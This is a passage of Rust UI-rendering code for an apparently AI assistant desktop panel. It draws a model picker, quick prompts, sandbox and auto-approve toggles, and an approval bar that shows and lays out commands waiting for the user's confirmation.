use super::{fill, fitted, label, line, mix, paint, rect, round, stroke};
use crate::{
    font::Font,
    ui::{Approval, Bounds, Hit, QUICK_VISIBLE, TOP, Ui},
};
use tiny_skia::{PathBuilder, Pixmap};

pub struct HeaderCache {
    text_budget: f32,
    id: String,
    family: String,
    effort: String,
    name: String,
    name_w: f32,
    effort_label: String,
    effort_w: f32,
}

pub fn menu(p: &mut Pixmap, f: &mut Font, ui: &Ui, b: Bounds, a: f32) {
    let m = &ui.picker;
    let s = &ui.style;
    let x = b.x;
    let left = x + 16.;
    let right = x + b.w - 16.;
    let divider = x + b.picker_divider();
    let family_end = divider - 11.;
    let level_start = divider + 11.;
    let t = TOP + 87.;
    let dim = paint(s.ink, a * 0.62);
    let ink = paint(s.ink, a);
    let accent = paint(s.blue, a);
    label(p, f, "Model", left + 9., t - 10., -12.5, &dim);
    let refresh = if ui.refreshing {
        "Refreshing…"
    } else {
        "Refresh"
    };
    let refresh_x = right - text_width(f, refresh, 12.5);
    let heading = fitted(f, "Reasoning", -12.5, refresh_x - level_start - 15.).0;
    label(p, f, &heading, level_start + 7., t - 10., -12.5, &dim);
    label(
        p,
        f,
        refresh,
        refresh_x,
        t - 10.,
        12.5,
        if ui.refreshing {
            &dim
        } else if ui.hover == Hit::Refresh {
            &ink
        } else {
            &accent
        },
    );
    let Some(current) = m.groups.get(m.family) else {
        label(
            p,
            f,
            if m.failed {
                "Couldn’t load models. Check AGY and refresh."
            } else {
                "Loading models from AGY…"
            },
            left + 9.,
            t + 25.,
            14.,
            &ink,
        );
        return;
    };
    let bottom = TOP + b.h - 15.;
    rect(
        p,
        divider,
        t + 3.,
        1.,
        (bottom - t - 6.).max(0.),
        &paint(s.ink, a * 0.09),
    );
    for (i, g) in m
        .groups
        .iter()
        .skip(m.first)
        .take(crate::models::VISIBLE)
        .enumerate()
    {
        let y = t + 36. * i as f32;
        if y + 33. > bottom {
            break;
        }
        let selected = i + m.first == m.family;
        let hot = ui.hover == Hit::Family(i);
        if selected || hot {
            fill(
                p,
                &round(left, y, family_end - left, 34., 10.),
                &paint(
                    if selected { s.blue } else { s.ink },
                    a * if selected { 0.16 } else { 0.075 },
                ),
            );
        }
        let name = fitted(f, &g[0].family, 14.5, family_end - left - 38.).0;
        label(
            p,
            f,
            &name,
            left + 10.,
            y + 22.,
            14.5,
            if selected { &accent } else { &ink },
        );
        if g.len() > 1 {
            line(
                p,
                &[
                    (family_end - 20., y + 13.),
                    (family_end - 16., y + 17.),
                    (family_end - 20., y + 21.),
                ],
                1.5,
                if selected { &accent } else { &dim },
            );
        }
    }
    if m.groups.len() > crate::models::VISIBLE {
        let h = 212. * crate::models::VISIBLE as f32 / m.groups.len() as f32;
        let pos = m.first as f32 / (m.groups.len() - crate::models::VISIBLE) as f32;
        rect(
            p,
            divider - 7.,
            t + (212. - h) * pos,
            2.,
            h,
            &paint(s.ink, a * 0.32),
        )
    }
    for (i, choice) in current
        .iter()
        .skip(m.first_level())
        .take(crate::models::VISIBLE)
        .enumerate()
    {
        let y = t + 36. * i as f32;
        if y + 33. > bottom {
            break;
        }
        let checked = choice.id == m.active.id
            || (choice.family == m.active.family && choice.effort == m.active.effort);
        let hot = ui.hover == Hit::Level(i) || (m.right && i + m.first_level() == m.level);
        if hot || checked {
            fill(
                p,
                &round(level_start, y, right - level_start, 34., 10.),
                &paint(
                    if checked { s.blue } else { s.ink },
                    a * if checked { 0.14 } else { 0.08 },
                ),
            );
        }
        label(
            p,
            f,
            if choice.effort.is_empty() {
                "Default"
            } else {
                &choice.effort
            },
            level_start + 10.,
            y + 22.,
            14.5,
            if checked { &accent } else { &ink },
        );
        if checked {
            line(
                p,
                &[
                    (right - 26., y + 17.),
                    (right - 22., y + 21.),
                    (right - 15., y + 13.),
                ],
                1.85,
                &accent,
            );
        }
    }
}


pub fn quick_picker(p: &mut Pixmap, f: &mut Font, ui: &Ui, b: &mut Bounds, a: f32) {
    use crate::config::PromptAttach;
    if ui.quick_prompts.is_empty() || a <= 0. {
        return;
    }
    let s = &ui.style;
    let x = b.x;
    let left = x + 16.;
    let right = x + b.w - 16.;
    let t = TOP + 87.;
    let bottom = TOP + b.h - 15.;
    let footer_y = bottom - 3.;
    let rows_bottom = bottom - 18.;
    let dim = paint(s.ink, a * 0.60);
    let ink = paint(s.ink, a);
    let accent = paint(s.blue, a);
    label(p, f, "Quick Prompts", left + 9., t - 10., -12.5, &dim);

    let len = ui.quick_prompts.len();
    let idx = ui.quick_picker_idx.min(len - 1);
    let first = if idx >= QUICK_VISIBLE {
        (idx + 1 - QUICK_VISIBLE).min(len.saturating_sub(QUICK_VISIBLE))
    } else {
        0
    };
    let has_scroll = len > QUICK_VISIBLE;
    let row_w = (b.w - 32. - if has_scroll { 8. } else { 0. }).max(120.);

    for (slot, (i, qp)) in ui
        .quick_prompts
        .iter()
        .enumerate()
        .skip(first)
        .take(QUICK_VISIBLE)
        .enumerate()
    {
        let y = t + 36. * slot as f32;
        if y + 33. > rows_bottom {
            break;
        }
        b.quick_rows[slot] = Some((i, y, row_w));
        let selected = i == idx;
        if selected || ui.hover == Hit::QuickPrompt(i) {
            fill(
                p,
                &round(left, y, row_w, 34., 10.),
                &if selected {
                    paint(s.blue, a * 0.16)
                } else {
                    paint(s.ink, a * 0.075)
                },
            );
        }
        let badge = match qp.attach {
            PromptAttach::None => None,
            PromptAttach::Full => Some("Full"),
            PromptAttach::Region => Some("Region"),
        };
        let row_end = left + row_w - 8.;
        let text_end = if let Some(lbl) = badge {
            let bw = text_width(f, lbl, 11.5) + 12.;
            let bx = row_end - bw;
            let by = y + 8.;
            fill(
                p,
                &round(bx, by, bw, 18., 6.),
                &paint(
                    if selected { s.blue } else { s.ink },
                    a * if selected { 0.16 } else { 0.08 },
                ),
            );
            label(
                p,
                f,
                lbl,
                bx + 6.,
                by + 13.,
                11.5,
                if selected { &accent } else { &dim },
            );
            bx - 10.
        } else {
            row_end - 2.
        };
        let text_x = left + 10.;
        let limit = (text_end - text_x).max(40.);
        let name_budget = (limit * 0.42).clamp(60., 160.);
        let (clean_name, name_w) = fitted(
            f,
            &qp.name
                .chars()
                .filter(|c| !c.is_control())
                .collect::<String>(),
            -13.5,
            name_budget,
        );
        label(
            p,
            f,
            &clean_name,
            text_x,
            y + 22.,
            -13.5,
            if selected { &accent } else { &ink },
        );
        let preview_budget = (limit - name_w - 10.).max(0.);
        if preview_budget > 24. {
            let body: String = qp
                .prompt
                .chars()
                .map(|c| if c.is_control() { ' ' } else { c })
                .take(120)
                .collect();
            let (preview, _) = fitted(f, body.trim(), 12.5, preview_budget);
            label(p, f, &preview, text_x + name_w + 10., y + 22., 12.5, &dim);
        }
    }

    if has_scroll {
        let track_h = (rows_bottom - t).max(36.);
        let thumb_h = (track_h * QUICK_VISIBLE as f32 / len as f32).max(20.);
        let pos = first as f32 / (len - QUICK_VISIBLE) as f32;
        rect(
            p,
            right - 3.,
            t + (track_h - thumb_h) * pos,
            2.,
            thumb_h,
            &paint(s.ink, a * 0.32),
        );
    }

    label(
        p,
        f,
        "↑↓ select · Enter insert · Esc close",
        left + 9.,
        footer_y,
        11.5,
        &paint(s.ink, a * 0.50),
    );
}

pub fn header(
    p: &mut Pixmap,
    f: &mut Font,
    ui: &Ui,
    b: &mut Bounds,
    a: f32,
    e: f32,
    cache: &mut Option<HeaderCache>,
) {
    let s = &ui.style;
    let cy = TOP + 30.;
    let right = b.x + b.w;
    b.model_end = Some(0.);
    let target_w = s.panel_width.clamp(420., 580.).round();
    let w_start = 374. + (target_w - 374.) * 0.38;
    let w_span = ((target_w - 374.) * 0.48).max(1.);
    let t = a * ((e - 0.44) / 0.56).clamp(0., 1.) * ((b.w - w_start) / w_span).clamp(0., 1.);
    if ui.chat.approval.is_some() && e < 0.44 {
        let dot_a = a * ((0.44 - e) / 0.44).clamp(0., 1.);
        let dx = right - 95.;
        if let Some(halo) = PathBuilder::from_circle(dx, cy, 8.) {
            fill(p, &halo, &paint(s.warning(), dot_a * 0.22));
        }
        if let Some(dot) = PathBuilder::from_circle(dx, cy, 4.) {
            fill(p, &dot, &paint(s.warning(), dot_a));
        }
    }
    if t > 0. {
        let m = &ui.picker.active;
        let x = b.x + 56.;
        let supports_approvals = ui.provider_kind.supports_approvals();
        let badge_w = b.badge_width();
        let badge_x = right - 92. - badge_w;
        let sandbox_x = badge_x - 38.;
        let local_pill_w = if !supports_approvals && ui.provider_local {
            text_width(f, "Local", 11.5) + 14.
        } else {
            0.
        };
        let right_edge = if supports_approvals {
            sandbox_x - 10.
        } else if ui.provider_local {
            right - 92. - local_pill_w - 12.
        } else {
            right - 92.
        };
        let notice_w = if supports_approvals {
            (sandbox_x - 10. - x).max(60.)
        } else {
            (right_edge - x).max(80.)
        };
        if let Some((message, _)) = ui.notice {
            let (text, _) = fitted(f, message, 13., notice_w);
            label(p, f, &text, x, cy + 4., 13., &paint(s.blue, t));
        } else if ui.chat.approval.is_some() {
            let hint = if ui.hover == Hit::ApproveAlways || ui.approval_focus == Hit::ApproveAlways
            {
                if notice_w < 210. {
                    "This session only"
                } else {
                    "Exact command · this session only"
                }
            } else if ui.approval_focus != Hit::None {
                "Enter to confirm · Esc to edit"
            } else if notice_w < 185. {
                "Approval · Tab"
            } else {
                "Approval · Tab to choose"
            };
            let (text, _) = fitted(f, hint, 12.5, notice_w);
            label(p, f, &text, x, cy + 4., 12.5, &paint(s.warning(), t));
        } else if ui.hover == Hit::Sandbox && ui.sandbox_available() {
            let (msg, color) = if ui.sandbox {
                ("Sandbox on · click to disable", s.blue)
            } else {
                ("Sandbox off · click to enable", s.warning())
            };
            let (text, _) = fitted(f, msg, 12.5, notice_w);
            label(p, f, &text, x, cy + 4., 12.5, &paint(color, t * 0.95));
        } else if ui.hover == Hit::AutoApprove && ui.approval_available() {
            let (msg, color) = if ui.auto_approve {
                ("Auto-approve · click for safe mode", s.warning())
            } else {
                ("Safe mode · click to skip prompts", s.blue)
            };
            let (text, _) = fitted(f, msg, 12.5, notice_w);
            label(p, f, &text, x, cy + 4., 12.5, &paint(color, t * 0.95));
        } else if ui.hover == Hit::AutoApprove && supports_approvals && !ui.approval_available() {
            let msg = if ui.chat.waiting {
                "Unavailable while responding"
            } else if ui.turn > 0 && !ui.auto_approve {
                "Safe mode locked · Ctrl+N for new chat"
            } else if matches!(ui.attachment, crate::ui::Attachment::Ready(_)) {
                "Unavailable with screenshot attached"
            } else {
                "Safe mode unavailable"
            };
            let (text, _) = fitted(f, msg, 12.5, notice_w);
            label(p, f, &text, x, cy + 4., 12.5, &paint(s.warning(), t * 0.95));
        } else if let Some(url) = &ui.hovered_url {
            let (text, _) = fitted(f, url, 12.5, notice_w);
            label(p, f, &text, x, cy + 4., 12.5, &paint(s.blue, t * 0.9));
        } else if ui.provider_kind == crate::config::ProviderKind::Agy {
            // Reserve the chevron and the end of the hover background before fitting text.
            let text_budget = (right_edge - x - 31.).max(0.);
            let hc = match cache.as_mut() {
                Some(c)
                    if c.text_budget == text_budget
                        && c.id == m.id
                        && c.family == m.family
                        && c.effort == m.effort =>
                {
                    c
                }
                _ => {
                    let effort_src = if m.effort.is_empty() {
                        String::new()
                    } else {
                        format!("  {}", m.effort)
                    };
                    let (effort_label, effort_w) =
                        fitted(f, &effort_src, 14., 62_f32.min(text_budget * 0.5));
                    let (name, name_w) = fitted(f, m.title(), -15.5, text_budget - effort_w);
                    *cache = Some(HeaderCache {
                        text_budget,
                        id: m.id.clone(),
                        family: m.family.clone(),
                        effort: m.effort.clone(),
                        name,
                        name_w,
                        effort_label,
                        effort_w,
                    });
                    cache.as_mut().expect("header cached")
                }
            };
            let (w, ew) = (hc.name_w, hc.effort_w);
            b.model_end = Some((56. + w + ew + 31.).min(right_edge - b.x));
            if ui.hover == Hit::Model || ui.picker.open {
                fill(
                    p,
                    &round(x - 7., cy - 15., w + ew + 38., 30., 10.),
                    &paint(s.ink, t * 0.085),
                );
            }
            label(p, f, &hc.name, x, cy + 5., -15.5, &paint(s.ink, t));
            label(
                p,
                f,
                &hc.effort_label,
                x + w,
                cy + 5.,
                14.,
                &paint(s.ink, t * 0.68),
            );
            let chevron = x + w + ew + 13.;
            let d = if ui.picker.open { -1.65 } else { 1.65 };
            if !ui.chat.waiting {
                line(
                    p,
                    &[
                        (chevron - 3.5, cy - d),
                        (chevron, cy + d),
                        (chevron + 3.5, cy - d),
                    ],
                    1.5,
                    &paint(s.ink, t * 0.68),
                );
            }
        } else {
            let max_w = (right_edge - x).max(60.);
            let (provider_name, name_w) = fitted(f, ui.provider_kind.label(), -15.5, max_w);
            label(p, f, &provider_name, x, cy + 5., -15.5, &paint(s.ink, t));
            let mut end = 56. + name_w;
            if let Some(model) = ui.provider_model.as_deref() {
                let model_budget = (max_w - name_w).max(0.);
                if model_budget > 28. {
                    let suffix = format!("  {model}");
                    let (model_label, model_w) = fitted(f, &suffix, 13.5, model_budget);
                    label(
                        p,
                        f,
                        &model_label,
                        x + name_w,
                        cy + 5.,
                        13.5,
                        &paint(s.ink, t * 0.62),
                    );
                    end += model_w;
                }
            }
            b.model_end = Some((end + 7.).min(right_edge - b.x));
        }
        if supports_approvals {
            let draw_chip = |p: &mut Pixmap,
                             rect_x: f32,
                             rect_w: f32,
                             elevated: bool,
                             enabled: bool,
                             hot: bool,
                             down: bool| {
                let r = round(rect_x, cy - 13., rect_w, 26., 13.);
                let (rgb, fill_a, rim_a) = if elevated {
                    let fa = if down {
                        0.28
                    } else if hot {
                        0.21
                    } else {
                        0.13
                    };
                    let ra = if down {
                        0.68
                    } else if hot {
                        0.58
                    } else {
                        0.42
                    };
                    (s.warning(), fa, ra)
                } else if !enabled {
                    (s.ink, 0.03, 0.08)
                } else {
                    let fa = if down {
                        0.18
                    } else if hot {
                        0.115
                    } else {
                        0.055
                    };
                    let ra = if down {
                        0.32
                    } else if hot {
                        0.24
                    } else {
                        0.13
                    };
                    (s.ink, fa, ra)
                };
                if elevated && enabled {
                    let glow = round(rect_x - 1., cy - 14., rect_w + 2., 28., 14.);
                    fill(
                        p,
                        &glow,
                        &paint(s.warning(), t * if hot { 0.10 } else { 0.05 }),
                    );
                }
                fill(p, &r, &paint(rgb, t * fill_a));
                // Subtle top specular sheen for tactile glass depth.
                if enabled && !down {
                    let sheen = round(rect_x + 4., cy - 12., (rect_w - 8.).max(2.), 1.5, 0.75);
                    fill(
                        p,
                        &sheen,
                        &paint(
                            if elevated {
                                s.warning()
                            } else {
                                [255, 255, 255]
                            },
                            t * if elevated { 0.16 } else { 0.09 },
                        ),
                    );
                }
                stroke(p, &r, &paint(rgb, t * rim_a), 1.);
            };

            // Compact sandbox padlock capsule sits immediately left of the approval pill.
            let sb_enabled = ui.sandbox_available();
            let sb_hot = ui.hover == Hit::Sandbox && sb_enabled;
            let sb_down = sb_hot && ui.pressed == Hit::Sandbox;
            draw_chip(p, sandbox_x, 26., !ui.sandbox, sb_enabled, sb_hot, sb_down);
            let lock_alpha = if !sb_enabled {
                0.42
            } else if sb_down || sb_hot {
                0.98
            } else if ui.sandbox {
                if s.material.is_some() { 0.88 } else { 0.68 }
            } else {
                0.96
            };
            let lock_paint = if ui.sandbox {
                paint(s.ink, t * lock_alpha)
            } else {
                paint(s.warning(), t * lock_alpha)
            };
            let lx = sandbox_x + 13.;
            let shift_y = if sb_down { 0.5 } else { 0. };
            let body = round(lx - 4.8, cy - 0.6 + shift_y, 9.6, 7.2, 2.2);
            fill(
                p,
                &body,
                &paint(
                    if ui.sandbox { s.ink } else { s.warning() },
                    t * lock_alpha * if ui.sandbox { 0.16 } else { 0.22 },
                ),
            );
            stroke(p, &body, &lock_paint, 1.35);
            let mut shackle = PathBuilder::new();
            if ui.sandbox {
                shackle.move_to(lx - 2.8, cy - 0.6 + shift_y);
                shackle.line_to(lx - 2.8, cy - 3.6 + shift_y);
                shackle.cubic_to(
                    lx - 2.8,
                    cy - 6.8 + shift_y,
                    lx + 2.8,
                    cy - 6.8 + shift_y,
                    lx + 2.8,
                    cy - 3.6 + shift_y,
                );
                shackle.line_to(lx + 2.8, cy - 0.6 + shift_y);
            } else {
                // Smooth lifted open shackle makes the unlocked state instantly unmistakable.
                shackle.move_to(lx - 2.8, cy - 0.6 + shift_y);
                shackle.line_to(lx - 2.8, cy - 4.8 + shift_y);
                shackle.cubic_to(
                    lx - 2.8,
                    cy - 8.1 + shift_y,
                    lx + 2.8,
                    cy - 8.1 + shift_y,
                    lx + 2.8,
                    cy - 4.8 + shift_y,
                );
            }
            if let Some(path) = shackle.finish() {
                stroke(p, &path, &lock_paint, 1.35);
            }
            if let Some(dot) = PathBuilder::from_circle(lx, cy + 3.0 + shift_y, 1.15) {
                fill(p, &dot, &lock_paint);
            }

            // Approval mode capsule ("Safe mode" / "Auto-approve").
            let ap_enabled = ui.approval_available();
            let ap_hot = ui.hover == Hit::AutoApprove && ap_enabled;
            let ap_down = ap_hot && ui.pressed == Hit::AutoApprove;
            let pill_x = badge_x - 8.;
            let pill_w = badge_w + 6.;
            draw_chip(
                p,
                pill_x,
                pill_w,
                ui.auto_approve,
                ap_enabled,
                ap_hot,
                ap_down,
            );
            let ap_shift = if ap_down { 0.5 } else { 0. };
            if ui.auto_approve {
                let aa = if !ap_enabled { 0.52 } else { 0.98 };
                let auto = paint(s.warning(), t * aa);
                let mut bolt = PathBuilder::new();
                let bx = badge_x + 2.;
                bolt.move_to(bx + 6.5, cy - 6.2 + ap_shift);
                bolt.line_to(bx + 0.5, cy + 0.8 + ap_shift);
                bolt.line_to(bx + 4.2, cy + 0.8 + ap_shift);
                bolt.line_to(bx + 2.5, cy + 6.2 + ap_shift);
                bolt.line_to(bx + 9.2, cy - 1.2 + ap_shift);
                bolt.line_to(bx + 5.5, cy - 1.2 + ap_shift);
                bolt.close();
                if let Some(path) = bolt.finish() {
                    fill(p, &path, &auto);
                }
                let (_, lw) = fitted(f, "Auto-approve", 12.2, badge_w - 22.);
                let tx = badge_x + 15. + ((badge_w - 22. - lw).max(0.) * 0.5);
                label(p, f, "Auto-approve", tx, cy + 4.2 + ap_shift, 12.2, &auto);
            } else {
                let sa = if !ap_enabled {
                    0.42
                } else if ap_down || ap_hot {
                    0.96
                } else if s.material.is_some() {
                    0.86
                } else {
                    0.66
                };
                let safe = paint(s.ink, t * sa);
                let mut shield = PathBuilder::new();
                let sx = badge_x + 2.5;
                shield.move_to(sx + 5., cy - 6.2 + ap_shift);
                shield.cubic_to(
                    sx + 7.2,
                    cy - 6.2 + ap_shift,
                    sx + 9.6,
                    cy - 5.2 + ap_shift,
                    sx + 9.8,
                    cy - 4.4 + ap_shift,
                );
                shield.line_to(sx + 9.4, cy + 0.8 + ap_shift);
                shield.cubic_to(
                    sx + 9.1,
                    cy + 3.6 + ap_shift,
                    sx + 6.9,
                    cy + 5.5 + ap_shift,
                    sx + 5.,
                    cy + 6.4 + ap_shift,
                );
                shield.cubic_to(
                    sx + 3.1,
                    cy + 5.5 + ap_shift,
                    sx + 0.9,
                    cy + 3.6 + ap_shift,
                    sx + 0.6,
                    cy + 0.8 + ap_shift,
                );
                shield.line_to(sx + 0.2, cy - 4.4 + ap_shift);
                shield.cubic_to(
                    sx + 0.4,
                    cy - 5.2 + ap_shift,
                    sx + 2.8,
                    cy - 6.2 + ap_shift,
                    sx + 5.,
                    cy - 6.2 + ap_shift,
                );
                shield.close();
                if let Some(path) = shield.finish() {
                    fill(p, &path, &paint(s.ink, t * sa * 0.14));
                    stroke(p, &path, &safe, 1.25);
                }
                // Tiny checkmark inside shield signals active protection.
                line(
                    p,
                    &[
                        (sx + 3.0, cy + 0.2 + ap_shift),
                        (sx + 4.4, cy + 1.8 + ap_shift),
                        (sx + 7.1, cy - 1.5 + ap_shift),
                    ],
                    1.2,
                    &safe,
                );
                let (_, lw) = fitted(f, "Safe mode", 12.2, badge_w - 22.);
                let tx = badge_x + 16. + ((badge_w - 22. - lw).max(0.) * 0.5);
                label(p, f, "Safe mode", tx, cy + 4.2 + ap_shift, 12.2, &safe);
            }
        } else if ui.provider_local {
            let pill_x = right - 92. - local_pill_w;
            let pill = round(pill_x, cy - 11., local_pill_w, 22., 9.);
            fill(p, &pill, &paint(s.ink, t * 0.075));
            stroke(p, &pill, &paint(s.ink, t * 0.14), 1.);
            label(
                p,
                f,
                "Local",
                pill_x + 7.,
                cy + 4.,
                11.5,
                &paint(s.ink, t * 0.68),
            );
        }
        // Subtle hairline divider separating the header from the transcript.
        if e > 0.85 {
            rect(
                p,
                b.x + 18.,
                TOP + 56.,
                b.w - 36.,
                1.,
                &paint(s.ink, t * 0.065 * ((e - 0.85) / 0.15).min(1.)),
            );
        }
    }
    for (hit, x) in [(Hit::Expand, right - 65.), (Hit::Close, right - 30.)] {
        let hot = ui.hover == hit;
        let down = ui.pressed == hit && hot;
        let v = if down {
            0.18
        } else if hot {
            0.11
        } else {
            0.
        };
        if v > 0.
            && let Some(circle) = PathBuilder::from_circle(x, cy, 14.)
        {
            fill(p, &circle, &paint(s.ink, a * v));
        }
        let fg = paint(s.ink, a * if hot { 0.95 } else { 0.62 });
        if hit == Hit::Close {
            for sign in [-1., 1.] {
                line(
                    p,
                    &[(x - 4. * sign, cy - 4.), (x + 4. * sign, cy + 4.)],
                    1.6,
                    &fg,
                );
            }
        } else {
            let d = (1. - e * 2.) * 1.95;
            line(
                p,
                &[(x - 4.8, cy - d), (x, cy + d), (x + 4.8, cy - d)],
                1.7,
                &fg,
            );
        }
    }
}

pub fn capture_button(p: &mut Pixmap, ui: &Ui, b: Bounds, cy: f32, a: f32) {
    let s = &ui.style;
    let cx = b.x + 32.;
    let hot = ui.hover == Hit::Capture;
    let down = hot && ui.pressed == Hit::Capture;
    let active = ui.attachment.visible();
    let v = if down {
        0.18
    } else if hot {
        0.11
    } else if active {
        0.09
    } else {
        0.
    };
    if v > 0.
        && let Some(circle) = PathBuilder::from_circle(cx, cy, 14.)
    {
        fill(
            p,
            &circle,
            &paint(if active { s.blue } else { s.ink }, a * v),
        );
    }
    let fg = if active {
        paint(s.blue, a * if hot { 1. } else { 0.88 })
    } else {
        paint(s.ink, a * if hot { 0.95 } else { 0.62 })
    };
    let body = round(cx - 7.5, cy - 4., 15., 10.5, 2.8);
    stroke(p, &body, &fg, 1.4);
    line(
        p,
        &[
            (cx - 3.2, cy - 4.),
            (cx - 2.4, cy - 6.4),
            (cx + 2.4, cy - 6.4),
            (cx + 3.2, cy - 4.),
        ],
        1.4,
        &fg,
    );
    if let Some(lens) = PathBuilder::from_circle(cx, cy + 1.1, 2.5) {
        stroke(p, &lens, &fg, 1.4);
    }
}

fn accent_button(accent: [u8; 3], hot: bool, hover_mix: f32) -> ([u8; 3], [u8; 3]) {
    let [r, g, b] = accent.map(u32::from);
    let bright = (299 * r + 587 * g + 114 * b) / 1000 >= 150;
    let fg = if bright { [14, 16, 20] } else { [255; 3] };
    let bg = if hot {
        mix(accent, if bright { [0; 3] } else { [255; 3] }, hover_mix)
    } else {
        accent
    };
    (bg, fg)
}

const APPROVAL_ALLOW_W: f32 = 58.;
const APPROVAL_ALWAYS_W: f32 = 96.;
const APPROVAL_DENY_W: f32 = 54.;

fn text_width(f: &mut Font, text: &str, size: f32) -> f32 {
    let scale = size.abs() / f.em;
    let strong = size < 0.;
    text.chars()
        .map(|c| f.weight(c, strong).advance * scale)
        .sum()
}

fn approval_text_limit(bar_w: f32) -> f32 {
    let w = bar_w - 24.;
    let show_always = w >= 300.;
    let allow_x = w - 8. - APPROVAL_ALLOW_W;
    let always_x = allow_x - 6. - APPROVAL_ALWAYS_W;
    let deny_x = if show_always {
        always_x - 6. - APPROVAL_DENY_W
    } else {
        allow_x - 6. - APPROVAL_DENY_W
    };
    (deny_x - 10. - 12.).max(40.)
}

const COMPACT_APPROVAL_LINES: usize = 2;
// Leave the sixth row for page position and any upstream truncation warning.
const EXPANDED_APPROVAL_LINES: usize = 5;

fn truncation_marker(truncated_chars: Option<usize>) -> String {
    match truncated_chars {
        Some(n) => format!("… [truncated {n} chars]"),
        None => "… [truncated]".to_string(),
    }
}

fn fit_with_suffix(f: &mut Font, text: &str, size: f32, limit: f32, suffix: &str) -> String {
    let suffix_w = text_width(f, suffix, size);
    if suffix_w >= limit {
        return fitted(f, suffix, size, limit).0;
    }
    let sep = if suffix.starts_with('…') { " " } else { "" };
    let sep_w = if sep.is_empty() {
        0.
    } else {
        text_width(f, sep, size)
    };
    let scale = size.abs() / f.em;
    let strong = size < 0.;
    let prefix_limit = (limit - suffix_w - sep_w).max(0.);
    let mut prefix = String::new();
    let mut used = 0.;
    for c in text.chars() {
        let w = f.weight(c, strong).advance * scale;
        if used + w > prefix_limit {
            break;
        }
        prefix.push(c);
        used += w;
    }
    let trimmed = prefix.trim_end();
    if trimmed.is_empty() {
        suffix.to_string()
    } else {
        format!("{trimmed}{sep}{suffix}")
    }
}

fn take_line<'a>(f: &mut Font, text: &'a str, size: f32, limit: f32) -> (&'a str, &'a str) {
    let scale = size.abs() / f.em;
    let strong = size < 0.;
    let mut used = 0.;
    let mut fit_end = 0;
    let mut last_space = None;
    for (i, c) in text.char_indices() {
        let w = f.weight(c, strong).advance * scale;
        if used + w > limit && i > 0 {
            break;
        }
        used += w;
        fit_end = i + c.len_utf8();
        if c == ' ' {
            last_space = Some(i);
        }
    }
    if fit_end >= text.len() {
        return (text, "");
    }
    let split_at = last_space
        .filter(|&sp| sp > 0 && sp >= fit_end / 2)
        .unwrap_or(fit_end);
    text.split_at(split_at)
}

pub struct ApprovalLines {
    pub lines: Vec<String>,
    pub marker: Option<String>,
}

pub fn layout_approval_text(
    f: &mut Font,
    req: &Approval,
    limit: f32,
    max_lines: usize,
) -> ApprovalLines {
    let max_lines = max_lines.max(1);
    let full = if req.detail.is_empty() {
        req.title.clone()
    } else {
        format!("{} · {}", req.title, req.detail)
    };
    let mut lines = Vec::new();
    let mut rest = full.as_str();
    let mut overflowed = false;
    while !rest.is_empty() && lines.len() < max_lines {
        let (line, next) = take_line(f, rest, 12.5, limit);
        lines.push(line.trim_end().to_owned());
        rest = next.trim_start();
    }
    if !rest.is_empty() {
        overflowed = true;
    }
    if lines.is_empty() {
        lines.push(String::new());
    }
    let show_marker = overflowed || req.truncated_chars.is_some();
    if !show_marker {
        return ApprovalLines {
            lines,
            marker: None,
        };
    }
    let raw_marker = truncation_marker(req.truncated_chars);
    let marker = if text_width(f, &raw_marker, 12.5) <= limit * 0.65 {
        raw_marker
    } else {
        "… [truncated]".to_string()
    };
    if !overflowed {
        let last = lines.last().map(String::as_str).unwrap_or("");
        let combined = if last.is_empty() {
            marker.clone()
        } else {
            format!("{last} {marker}")
        };
        if text_width(f, &combined, 12.5) <= limit {
            if let Some(slot) = lines.last_mut() {
                *slot = combined;
            }
        } else if lines.len() < max_lines {
            lines.push(fitted(f, &marker, 12.5, limit).0);
        } else if let Some(slot) = lines.last_mut() {
            *slot = fit_with_suffix(f, slot, 12.5, limit, &marker);
        }
    } else if let Some(slot) = lines.last_mut() {
        *slot = fit_with_suffix(f, slot, 12.5, limit, &marker);
    }
    ApprovalLines {
        lines,
        marker: Some(marker),
    }
}

// Cache by request identity and panel width. Never page through the compact
// preview: its last line may have been shortened to fit the warning marker.
pub struct ApprovalLayout {
    id: u64,
    width: f32,
    compact: ApprovalLines,
    review: Vec<String>,
}

impl ApprovalLayout {
    pub fn matches(&self, req: &Approval, width: f32) -> bool {
        self.id == req.id && self.width == width
    }

    pub fn new(f: &mut Font, req: &Approval, width: f32) -> Self {
        let limit = approval_text_limit(width);
        let compact = layout_approval_text(f, req, limit, COMPACT_APPROVAL_LINES);
        let mut review = Vec::new();
        if compact.marker.is_some() {
            let full = if req.detail.is_empty() {
                req.title.clone()
            } else {
                format!("{} · {}", req.title, req.detail)
            };
            let mut rest = full.as_str();
            while !rest.is_empty() {
                let (line, next) = take_line(f, rest, 12.5, limit);
                review.push(line.trim_end().to_owned());
                rest = next.trim_start();
            }
        }
        Self { id: req.id, width, compact, review }
    }

    pub fn height(&self, expanded: bool) -> f32 {
        let count = if expanded && !self.review.is_empty() {
            self.review.len().min(EXPANDED_APPROVAL_LINES) + 1
        } else {
            self.compact.lines.len()
        };
        if count <= 1 { 42. } else { 20. + count as f32 * 18. }
    }
}

fn draw_approval_line(
    p: &mut Pixmap,
    f: &mut Font,
    text: &str,
    marker: Option<&str>,
    pos: (f32, f32),
    a: f32,
    style: &crate::ui::Style,
) {
    let (x, y) = pos;
    let ink_rgb = style.ink;
    if let Some(m) = marker {
        if let Some(prefix) = text.strip_suffix(m) {
            label(p, f, prefix, x, y, 12.5, &paint(ink_rgb, a * 0.9));
            let px = x + text_width(f, prefix, 12.5);
            label(p, f, m, px, y, 12.5, &paint(style.warning(), a * 0.95));
        } else {
            label(p, f, text, x, y, 12.5, &paint(style.warning(), a * 0.95));
        }
    } else {
        label(p, f, text, x, y, 12.5, &paint(ink_rgb, a * 0.9));
    }
}

pub fn approval(p: &mut Pixmap, f: &mut Font, ui: &Ui, b: &mut Bounds, a: f32, layout: &ApprovalLayout) {
    let Some(req) = ui.chat.approval.as_ref() else {
        return;
    };
    b.approval_text_rect = None;
    b.approve_rect = None;
    b.approve_always_rect = None;
    b.deny_rect = None;
    if a <= 0. {
        return;
    }
    let s = &ui.style;
    let field_top = TOP + b.h - 12. - b.field_h;
    let bar_h = (b.approval_h - 8.).max(34.);
    let bar_y = field_top - 8. - bar_h;
    let x = b.x + 12.;
    let w = b.w - 24.;
    if w < 200. || bar_y < TOP + 58. {
        return;
    }
    let pill = round(x, bar_y, w, bar_h, 12.);
    // Keep windows behind the overlay from showing through the decision itself.
    fill(p, &pill, &paint(mix(s.surface, s.ink, 0.085), a));
